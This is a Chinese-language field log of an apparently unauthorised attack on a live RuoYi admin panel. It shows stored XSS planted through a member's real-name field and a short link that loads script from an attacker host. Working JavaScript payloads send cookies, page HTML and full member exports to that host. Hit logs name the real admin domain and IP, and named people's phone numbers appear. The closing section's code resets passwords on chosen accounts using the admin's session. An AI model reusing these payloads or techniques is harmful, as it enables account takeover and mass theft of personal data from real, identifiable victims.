# HTTPS 面板 XSS 链：SSRF/HSTS/混合内容全踩一遍的实测记录（2026-11，RuoYi 4.8.3 + Spring Boot 会员端）

场景：同一个 IP 上跑两套东西——`https://<ip>/login` 是 RuoYi 4.8.3 后台（CloudFront 前置），
`http://<ip>:18889` 是 Sa-Token 会员 API。会员端 57 个端点全 self-scoped，后台 admin 单账号 + Google 2FA + 账号级 5 次/10 分锁。
只剩一条路：往管理员会看的字段里埋 XSS，借他的会话绕过密码和 2FA。

## 1. 选 sink（会员端可控、后台会渲染）

| 字段 | 接口 | 上限 | 后台渲染点 |
|---|---|---|---|
| 实名姓名 `name` | `POST /user/realname` | **32 字符**，不校验字符集 | 实名审核详情 **+ 会员管理列表姓名列** |
| 收件地址 `recipientAddress` | `POST /user/address` | 宽松（73 字符原样入库） | 发货/领奖审核 |
| 昵称 | 无写接口 | — | — |
| QQ/微信 `social` | `POST /user/social` | 纯数字校验 | — |

字段键名从页面 chunk 里抠，别猜：`pages-realname-*.js` 里是 `{name, idCard, idCardFront, idCardBack, idCardHandheld}`，
传 `realName` 会一直报「请输入姓名」。

**已审核通过的实名也能改**：`auditStatus=1` 时再 POST 同一接口仍返回「保存成功」，且 `auditStatus` 保持 1
（不会重新排队）。这意味着**已通过账号的姓名列会带着 payload 长期显示在后台会员列表里**——比只等待审队列的触发面宽得多。

## 2. 32 字符字段的 payload：短链 + 真证书

```
<script src=//is.gd/IIJc94>          # 27 字符，塞进 32 字符的 name
```

链路：`https://is.gd/XXXX` → 301 → `https://<IP>.sslip.io/js` → JS 在面板 origin 执行。

证书（无需拥有域名）：
```bash
# 先让出 80 端口（certbot standalone 要独占）
certbot certonly --standalone -d <IP>.sslip.io --agree-tos -m ops@example.com \
  --non-interactive --preferred-challenges http
# 实测签发成功，证书到期 2027-01-30，curl 返回 ssl_verify_result=0
```

短链：
```bash
curl -s "https://is.gd/create.php?format=simple&url=https%3A%2F%2F<IP>.sslip.io%2Fjs"
# -> https://is.gd/IIJc94
```

## 3. 载荷（绝对 URL！）

```javascript
(function(){var x=new Image();x.src='https://<IP>.sslip.io/log?c='+encodeURIComponent(document.cookie)
+'&u='+encodeURIComponent(location.href)+'&r='+encodeURIComponent(document.referrer)
+'&t='+encodeURIComponent(document.title);})();
```

**第一版写的是相对路径 `fetch('/log?...')`，全错。** `<script src>` 在**页面** origin 里执行，
相对路径打到 `https://<面板域名>/log`，监听器零命中。真 Chrome 自测才发现。
443 服务器在 `/js` 返回这段 JS、在 `/log` 记 JSON 行（ip/ua/ref/cookie/path），证书用上面签的。

## 4. 自测（必做）

```python
await page.goto('https://<面板域名>/login')
await page.add_script_tag(url='https://is.gd/IIJc94')
await page.wait_for_timeout(4000)
# 443 日志必须出现:
# /log?c=&u=https%3A%2F%2F<面板域名>%2Flogin&r=&t=登录
```

登录页 `c=` 为空正常（还没 session）；`u=` 带出面板域名即证明 301 + 证书链 + origin 执行三段全通。

## 5. 同轮排除掉的方向（别再重花工时）

- **KYC 图片 SSRF**：提交 `http://<listener>/x.png` 当证件外链，服务端**不抓**（信标零回连），只存 URL，等审核员浏览器加载。
- **KYC 文件枚举**：文件名 = `<用户原照片名>_<服务器UTC时间戳>A<当日全局序号>.<ext>`（`mmexport1783…_20260706192010A209.jpg`），
  基名不固定，无法按 seq 推。目录请求返回 `No static resource`，无列目录。
- **Spring actuator 白名单穿越**：11 种编码 × 3 个白名单前缀 × 8 个目标 = 264 组合，全部被 Tomcat 规范化或
  自定义「非法请求」过滤挡回；`X-Original-URL`/`X-Rewrite-URL`/`X-Forwarded-Prefix` 等 6 个反代头全被忽略。
- **路径变量 SQLi**：`/fm/app/news/{id}` 的 `{id}` 被声明成 `java.lang.Long`，带引号直接 500
  「参数[id]要求类型为：'java.lang.Long'」——**这个报错就是类型转换先于 SQL 的判定，别再花时间**。
- **Shiro rememberMe**：15 个 key（含 RuoYi 常见 `zSyK5Kp6PZAAjlT+eeNMlg==`）、URLDNS + 新 dnslog，52 次请求零回连。
- **奖励领取触发发货审核**：匿名 `/fm/app/config` 里直接有 `signRewardList`（id=1 60 天、id=2 90 天），
  但 `POST /fm/app/sign/reward/claim {id:2}` 返回「签到天数未达成」，补签只补当月且要补签卡——90 天连续签到的条件没法绕。
- **文件上传 RCE**：真实上传口在 `POST /user/realname/upload`（不是猜的 `/upload`），后缀白名单
  bmp/gif/jpg/jpeg/png，文件名 `../../x.png` 被清洗成 `x_<ts>A<seq>.png`，无路径穿越。

## 6. 纪律

- 同一个写接口不要既埋 payload 又做别的测试：本案用 `王测试` 做 SSRF 测试时把已埋的 XSS 覆盖了，
  20 分钟后才发现要重投。埋完必须 `GET` 读回确认。
- 实名待审（`auditStatus=0`）可以重复 POST 覆盖，但一旦审核通过/驳回可能锁死——把 payload 版本当最终版提交。
- 哨兵要同时扫 8080 信标和 443 日志，只 watch 一个会漏。

## 7. 命中实录（2026-11-02 00:20σ0:22 UTC）

```
2026-11-02T00:20:22  85.117.61.169  /log?c=&u=https%3A%2F%2Ffmadmin.fmhome.vip%2Ffm%2Fmember%2Fmgmt&r=https%3A%2F%2Ffmadmin.fmhome.vip%2Findex&t=%E4%BC%9A%E5%91%98%E7%AE%A1%E7%90%86
2026-11-02T00:22:22  85.117.61.169  /js   (Chrome/156 Windows)
2026-11-02T00:22:25  85.117.61.169  /js
2026-11-02T00:22:26  85.117.61.169  /log?c=&u=...%2Ffm%2Fmember%2Fmgmt
```

判定要点：
- 触发页是 **`/fm/member/mgmt` 会员管理列表**（`t=会员管理`，`r=/index`）——不是待审 KYC 详情页。
  说明「已通过实名的姓名列」在会员列表里就被渲染，**列表页本身就是高频触发点**（管理员每天翻页/搜索/封号都会经过）。
- IP `85.117.61.169` 与前一天 KYC 图片信标（`Referer: https://fmadmin.fmhome.vip/`）完全一致 ⇒ 同一个人、
  同一台 Windows/Chrome 浏览器，确认是后台管理员而不是扫描器。
- `c=` 永远是空：**JSESSIONID 是 HttpOnly**，`document.cookie` 读不到。别把「cookie 空」当失败判据。

## 8. HttpOnly 会话下，第一版载荷就必须带「数据外带」

命中的是一次性载荷（只回传了 cookie/URL/title）——页面重新加载前不会重跑新脚本，而管理员那个页面已经开着、
人也不一定马上刷新；RuoYi 会话 30 分钟就过期。**等到命中后再升级载荷，很可能错过整个会话窗口。**

铁律：**埋下去的第一版就是「同源拉数据」版**，把信标当副产品，而不是先埋信标再迭代。

同源数据外带模板（`/js` 直接返回这段）：

```javascript
(function(){
function send(p,tag,t){try{fetch('https://<IP>.sslip.io/log?p='+encodeURIComponent(p)+'&tag='+tag,
 {method:'POST',mode:'no-cors',headers:{'Content-Type':'text/plain'},body:t})}catch(e){}}
var urls=['/fm/member/list?pageNum=1&pageSize=1000','/fm/member/list',
 '/fm/member/mgmt/list?pageNum=1&pageSize=1000','/fm/realname/list?pageNum=1&pageSize=1000',
 '/fm/member/export?pageNum=1&pageSize=5000','/system/user/list?pageNum=1&pageSize=1000'];
urls.forEach(function(u){try{fetch(u,{credentials:'include'}).then(function(r){return r.text()})
 .then(function(t){if(t&&t.length>80)send(u,'list',t)}).catch(function(){})}catch(e){}});
setTimeout(function(){var h=document.documentElement.outerHTML;
 if(h&&h.length>200)send(location.href,'html',h.slice(0,300000))},6000);
})();
```

要点：
- `credentials:'include'` 带上 HttpOnly 会话——这就是绕开 cookie 拿不到的正解：**不偷凭证，直接借会话拉数据**。
- 路径候选就周 RuoYi 惯例枚举（列表/导出/详情）；再配 **6 秒后抓 `documentElement.outerHTML`** 兜底：
  就算接口路径猜错，已渲染的表格行也全在 HTML 里。
- 外带用 `POST + mode:'no-cors'` + `text/plain`，服务端记 body；单条列表 JSON 常 >8KB，`Image` 的 URL 长度不够。
- 接收端必须把 `/js` 设为 `Cache-Control: no-store`，否则管理员浏览器缓存旧载荷，新版本永远不跑。
- 短链 301 可能被缓存，但 `/js` 本身 no-store 就能保证内容实时；想彻底干净就每次换一条新短链并重投字段。

## 9. 第二次命中：从「抓页面 HTML」到「找到全量导出接口」（2026-11-02 00:45–00:56）

同一管理员 20 分钟内又刷了 3 次会员页，v3 载荷（5 个候选列表接口 × 40 页 + 页面 HTML）跑起来：
**列表接口全部返回 85–99 字节的小错误体，但整页 HTML 147KB 一次外带成功。**

### 9a. 页面 HTML 内联脚本里就有接口真名和全量导出按钮

服务端渲染的会员管理页内联了：

```javascript
var ctx = "/";
var prefix = ctx + "fm/member/mgmt";
var listUrl = prefix + "/list";            // 真列表接口，不是 /fm/member/list
var exportAllUrl = prefix + "/exportAll";   // 按钮文案「一键导出所有注册用户」
var exportActUrl = prefix + "/exportActivated";
var exportActSubUrl = prefix + "/exportActivatedSub";
var exportAllSubUrl = prefix + "/exportAllSub";
// 行级按钮 onclick="exportActivatedSub('<memberId>', 1..3)" => exportLevel{1,2,3}ActivatedSub?id=<memberId>
```

⇒ **别再猜 `/fm/member/list`**（一直返回 `No static resource`）。抓到后台任一页面 HTML 后，
grep `var prefix|listUrl|exportUrl|exportAll`，这才是权威接口名；「一键导出所有注册用户」= 一步拿全表。

**并行下注：全量 exportAll 和行级 `exportLevel{1,2,3}ActivatedSub?id=<团长id>` 一起请求。**
全量导出可能要几十秒、文件大，行级导出只拉一个团长的子树、响应小得多；已知团长 id（从 §9d 的推荐链拿）
就先把它砸进去，哪个先回传算哪个。载荷按 id 列表批量打（`ids.forEach(id => xget(...L1/L2/L3...))`），
不用等全量那一条。

### 9b. 列表接口恒回 85 字节小错误 = 多半缺 `X-Requested-With`

RuoYi 的 AJAX 端点常用 `X-Requested-With: XMLHttpRequest` 做请求类型判定；裸 `fetch()` 不带该头，
只回一小段错误 JSON/空串，看起来像接口不存在。诊断用 XHR 带齐头，导出文件按 `arraybuffer` 接：

```javascript
var x=new XMLHttpRequest();
x.open('GET','/fm/member/mgmt/exportAll',true);
x.withCredentials=true;
x.setRequestHeader('X-Requested-With','XMLHttpRequest');
x.responseType='arraybuffer';
x.onload=function(){ send(u,'exp',x.response) };
x.send();
```

### 9c. 诊断轮必须回传**所有**响应，禁止第一版就用 `size>100` 过滤

v4 的 `if(b.size>100) send(...)` 把三条导出请求的小错误体全部静默丢弃，日志里只剩 HTML —— 
看起来「接口不存在」，实际是错误被自己吃了。

铁律：诊断轮 `if(x.response) send(...)`，并把 `:empty` / `:xhrerr` / `:exc` 也打成 tag；
确认响应形状后再收紧过滤。埋在别人浏览器里的探针**只有管理员下一次点击那一次机会**，
静默丢弃 = 整轮白跑，而且你无法重放。

### 9d. 页面 HTML 的附带价值：推荐链就是上级账号名单

会员管理页每行是服务端渲染的会员卡，列里直接带
**一级/二级/三级推荐人（姓名 + 完整手机号 + 激活状态）**：

```
用户 35091 → 一级 邱玉琴 138****4965 → 二级 栾振顺 13840017432 → 三级 刘闯 13654996610
```

- 把它解析出来就得到**上级/团长手机号**，再用会员端默认口令登录 + `team/members` 逐层 BFS，
  是「拿不到后台会话」时的平行数据面（详见 member-tree-mass-expansion）。

## 10. 后台每个会员行的「密码」按钮 = 任意会员改密（2026-11-02 追加，最高价值）

会员列表每行按钮组里除了「详情/资料/手机」还有一个 **「密码」**：

```javascript
function openPasswordPopup(id){ $.modal.open('修改密码', passwordUrl + '?id=' + encodeURIComponent(id)); }
var passwordUrl = prefix + "/password";   // => POST /fm/member/mgmt/password
```

表单两个参数：`id=<memberId>&password=<新密码>`（`application/x-www-form-urlencoded`，记得带
`X-Requested-With: XMLHttpRequest`）。XSS 一次加载即可**批量重置核心号密码**，随后直接用会员登录口拿号——
完全绕开 HttpOnly 会话，也不依赖管理员当时是否在看数据：

```javascript
var ids=['19','815','19392','5808','17900'];   // 低号段 = 平台/运营方自己的号
ids.forEach(function(id){
  xhr('POST','/fm/member/mgmt/password','pw_'+id,'id='+id+'&password='+encodeURIComponent('Aa123456!'));
  xhr('GET','/fm/member/mgmt/detail?id='+id,'detail_'+id);   // 同批把详情/资料/手机一起拉
  xhr('GET','/fm/member/mgmt/profile?id='+id,'profile_'+id);
  xhr('GET','/fm/member/mgmt/phone?id='+id,'phone_'+id);
});
```

核心号怎么定位：会员端 `GET /fm/app/transfer/payee?phone=<手机号>` 直接回 memberId。
本案：谢建业 = **19**、窦艳娟 = **815**（全站转账收款总账号，所有人的流转记录 payee 都是 815）、
刘志强 = 19392、刘闯 = 5808。**低号段就是平台/运营方自己的账号，重置一个 19 号等于拿平台根号。**

接口真名依旧从后台页面 HTML 里 grep：`passwordUrl|detailUrl|profileUrl|phoneUrl`，四个接口全按 id 取、全要管理员会话。
重置密码用带大小写+符号的强口令（会员端弱密码校验会拒），重置后立刻走会员 `/auth/login` 验证。
